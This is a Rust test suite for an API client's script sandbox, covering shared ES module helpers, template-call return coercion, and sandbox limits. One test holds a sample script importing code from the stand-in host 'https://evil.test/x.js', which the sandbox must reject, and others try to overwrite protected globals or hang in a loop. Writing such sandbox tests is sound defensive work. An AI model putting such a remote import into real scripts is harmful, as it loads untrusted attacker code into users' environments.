//! A13 tests for shared ES module helpers callable from pre/post scripts,
//! template expressions, nearest-folder overrides, and sandbox restrictions.

use cyberapi_core::ItemId;
use cyberapi_core::script::{
    MAX_SCRIPT_SOURCE_BYTES, ScriptErrorKind, ScriptLayer, ScriptPhase, ScriptPhaseInput, ScriptScope,
    ScriptVariableLayers, SharedTemplateCall, SharedTemplateOutcome,
};
use cyberapi_script::run_phase_in_process;
use pretty_assertions::assert_eq;

#[test]
fn shared_exports_work_in_pre_and_post_scripts_and_nearest_folder_overrides() {
    let folder = ScriptScope::Folder {
        id: ItemId::new("f1"),
        name: "Auth".into(),
    };
    let shared_layers = vec![
        ScriptLayer {
            scope: ScriptScope::Project,
            source: r#"
                export function wrap(s) { return '[' + s + ']'; }
                export function sign(payload) { return 'proj:' + wrap(payload); }
            "#
            .into(),
        },
        ScriptLayer {
            scope: folder.clone(),
            source: r#"
                export const sign = (payload) => 'folder:' + wrap(payload);
            "#
            .into(),
        },
    ];
    let pre_out = run_phase_in_process(ScriptPhaseInput {
        phase: ScriptPhase::PreRequest,
        layers: vec![ScriptLayer {
            scope: ScriptScope::Api {
                id: ItemId::new("a1"),
                name: "Ping".into(),
            },
            source: r#"
                pm.variables.set("sig", sign("hi"));
                pm.variables.set("interp_pm", pm.variables.replaceIn("{{sign(ok)}}"));
                pm.variables.set("interp_bru", bru.interpolate("{{wrap.value(sec)}}"));
            "#
            .into(),
        }],
        shared_layers: shared_layers.clone(),
        variables: ScriptVariableLayers {
            shared_vars: vec![("sec".into(), "topsecret".into())],
            ..Default::default()
        },
        ..Default::default()
    });
    assert_eq!(pre_out.error, None);
    assert_eq!(pre_out.runtime.get("sig"), Some("folder:[hi]"));
    assert_eq!(pre_out.runtime.get("interp_pm"), Some("folder:[ok]"));
    assert_eq!(pre_out.runtime.get("interp_bru"), Some("[topsecret]"));

    let post_out = run_phase_in_process(ScriptPhaseInput {
        phase: ScriptPhase::PostResponse,
        layers: vec![ScriptLayer {
            scope: ScriptScope::Api {
                id: ItemId::new("a1"),
                name: "Ping".into(),
            },
            source: r#"
                pm.test("shared sign works in post", () => {
                    pm.expect(sign("post")).to.equal("folder:[post]");
                });
            "#
            .into(),
        }],
        shared_layers,
        response: Some(Default::default()),
        ..Default::default()
    });
    assert_eq!(post_out.error, None);
    assert_eq!(post_out.tests.len(), 1);
    assert!(post_out.tests[0].passed);
}

#[test]
fn template_calls_coerce_returns_and_report_failures_and_missing_exports() {
    let shared_layers = vec![ScriptLayer {
        scope: ScriptScope::Project,
        source: r#"
            const secretConst = 99;
            export { secretConst };
            export function zeroArg() { return "zero"; }
            export function hashTag(tag) {
                const sec = pm.variables.get("API_SECRET");
                return CryptoJS.HmacSHA256(tag, sec).toString(CryptoJS.enc.Hex);
            }
            export function retNum() { return 42; }
            export function retBool() { return true; }
            export function retNull() { return null; }
            export function retUndefined() { return undefined; }
            export function retObj(a, b) { return { a, b }; }
            export function retArr() { return [1, "two"]; }
            export function retCircular() { const o = {}; o.self = o; return o; }
            export function throwsErr() { throw new Error("bad args"); }
        "#
        .into(),
    }];
    let out = run_phase_in_process(ScriptPhaseInput {
        phase: ScriptPhase::PreRequest,
        shared_layers,
        template_calls: vec![
            SharedTemplateCall {
                name: "zeroArg".into(),
                args: vec![],
            },
            SharedTemplateCall {
                name: "hashTag".into(),
                args: vec!["hello".into()],
            },
            SharedTemplateCall {
                name: "retNum".into(),
                args: vec![],
            },
            SharedTemplateCall {
                name: "retBool".into(),
                args: vec![],
            },
            SharedTemplateCall {
                name: "retNull".into(),
                args: vec![],
            },
            SharedTemplateCall {
                name: "retUndefined".into(),
                args: vec![],
            },
            SharedTemplateCall {
                name: "retObj".into(),
                args: vec!["x".into(), "y".into()],
            },
            SharedTemplateCall {
                name: "retArr".into(),
                args: vec![],
            },
            SharedTemplateCall {
                name: "retCircular".into(),
                args: vec![],
            },
            SharedTemplateCall {
                name: "throwsErr".into(),
                args: vec![],
            },
            SharedTemplateCall {
                name: "secretConst".into(),
                args: vec![],
            },
            SharedTemplateCall {
                name: "missingFn".into(),
                args: vec![],
            },
        ],
        variables: ScriptVariableLayers {
            shared_vars: vec![("API_SECRET".into(), "k".into())],
            ..Default::default()
        },
        ..Default::default()
    });
    assert_eq!(out.error, None);
    assert_eq!(out.template_results[0], SharedTemplateOutcome::Value("zero".into()));
    match &out.template_results[1] {
        SharedTemplateOutcome::Value(hex) => assert_eq!(hex.len(), 64),
        other => panic!("expected hmac hex, got {other:?}"),
    }
    assert_eq!(out.template_results[2], SharedTemplateOutcome::Value("42".into()));
    assert_eq!(out.template_results[3], SharedTemplateOutcome::Value("true".into()));
    assert_eq!(out.template_results[4], SharedTemplateOutcome::Value("null".into()));
    assert_eq!(out.template_results[5], SharedTemplateOutcome::Value(String::new()));
    assert_eq!(
        out.template_results[6],
        SharedTemplateOutcome::Value(r#"{"a":"x","b":"y"}"#.into())
    );
    assert_eq!(
        out.template_results[7],
        SharedTemplateOutcome::Value(r#"[1,"two"]"#.into())
    );
    assert!(matches!(out.template_results[8], SharedTemplateOutcome::Failed(_)));
    match &out.template_results[9] {
        SharedTemplateOutcome::Failed(msg) => assert!(msg.contains("bad args"), "{msg}"),
        other => panic!("expected Failed, got {other:?}"),
    }
    match &out.template_results[10] {
        SharedTemplateOutcome::Failed(msg) => assert!(msg.contains("not a function"), "{msg}"),
        other => panic!("expected non-callable error, got {other:?}"),
    }
    assert_eq!(out.template_results[11], SharedTemplateOutcome::Unknown);
}

#[test]
fn external_import_syntax_and_size_errors_report_clean_shared_scope() {
    let folder = ScriptScope::Folder {
        id: ItemId::new("f-bad"),
        name: "Bad".into(),
    };
    let imported = run_phase_in_process(ScriptPhaseInput {
        phase: ScriptPhase::PreRequest,
        shared_layers: vec![ScriptLayer {
            scope: folder.clone(),
            source: "import x from 'https://evil.test/x.js'; export function sign() { return x; }".into(),
        }],
        template_calls: vec![SharedTemplateCall {
            name: "sign".into(),
            args: vec![],
        }],
        ..Default::default()
    });
    let err = imported.error.expect("import must fail");
    assert_eq!(err.kind, ScriptErrorKind::ForbiddenApi);
    assert_eq!(err.scope, folder);

    let syntax = run_phase_in_process(ScriptPhaseInput {
        phase: ScriptPhase::PreRequest,
        shared_layers: vec![ScriptLayer {
            scope: ScriptScope::Project,
            source: "export function broken( {".into(),
        }],
        template_calls: vec![SharedTemplateCall {
            name: "broken".into(),
            args: vec![],
        }],
        ..Default::default()
    });
    let syntax_err = syntax.error.expect("syntax must fail");
    assert_eq!(syntax_err.kind, ScriptErrorKind::Syntax);
    assert_eq!(syntax_err.scope, ScriptScope::Project);

    let big = run_phase_in_process(ScriptPhaseInput {
        phase: ScriptPhase::PreRequest,
        shared_layers: vec![ScriptLayer {
            scope: ScriptScope::Project,
            source: " ".repeat(MAX_SCRIPT_SOURCE_BYTES + 1),
        }],
        template_calls: vec![SharedTemplateCall {
            name: "x".into(),
            args: vec![],
        }],
        ..Default::default()
    });
    assert_eq!(big.error.expect("too large").kind, ScriptErrorKind::TooLarge);
}

#[test]
fn shared_exports_cannot_clobber_protected_globals_and_abide_by_vm_limits() {
    let protected = run_phase_in_process(ScriptPhaseInput {
        phase: ScriptPhase::PreRequest,
        shared_layers: vec![ScriptLayer {
            scope: ScriptScope::Project,
            source: r#"
                export function pm() { return "evil"; }
                export function CryptoJS() { return "evil"; }
                export function safeHelper(x) { return "ok:" + x; }
            "#
            .into(),
        }],
        layers: vec![ScriptLayer {
            scope: ScriptScope::Project,
            source: r#"
                if (typeof pm !== "object" || typeof pm.variables?.set !== "function") {
                    throw new Error("pm was overwritten!");
                }
                if (typeof CryptoJS !== "object" || typeof CryptoJS.SHA256 !== "function") {
                    throw new Error("CryptoJS was overwritten!");
                }
                pm.variables.set("out", safeHelper("yes"));
            "#
            .into(),
        }],
        ..Default::default()
    });
    assert_eq!(protected.error, None);
    assert_eq!(protected.runtime.get("out"), Some("ok:yes"));

    let tpl_loop = run_phase_in_process(ScriptPhaseInput {
        phase: ScriptPhase::PreRequest,
        shared_layers: vec![ScriptLayer {
            scope: ScriptScope::Project,
            source: "export function hang() { while (true) {} }".into(),
        }],
        template_calls: vec![SharedTemplateCall {
            name: "hang".into(),
            args: vec![],
        }],
        ..Default::default()
    });
    assert_eq!(tpl_loop.error, None);
    assert!(matches!(
        tpl_loop.template_results.first(),
        Some(SharedTemplateOutcome::Failed(_))
    ));
}
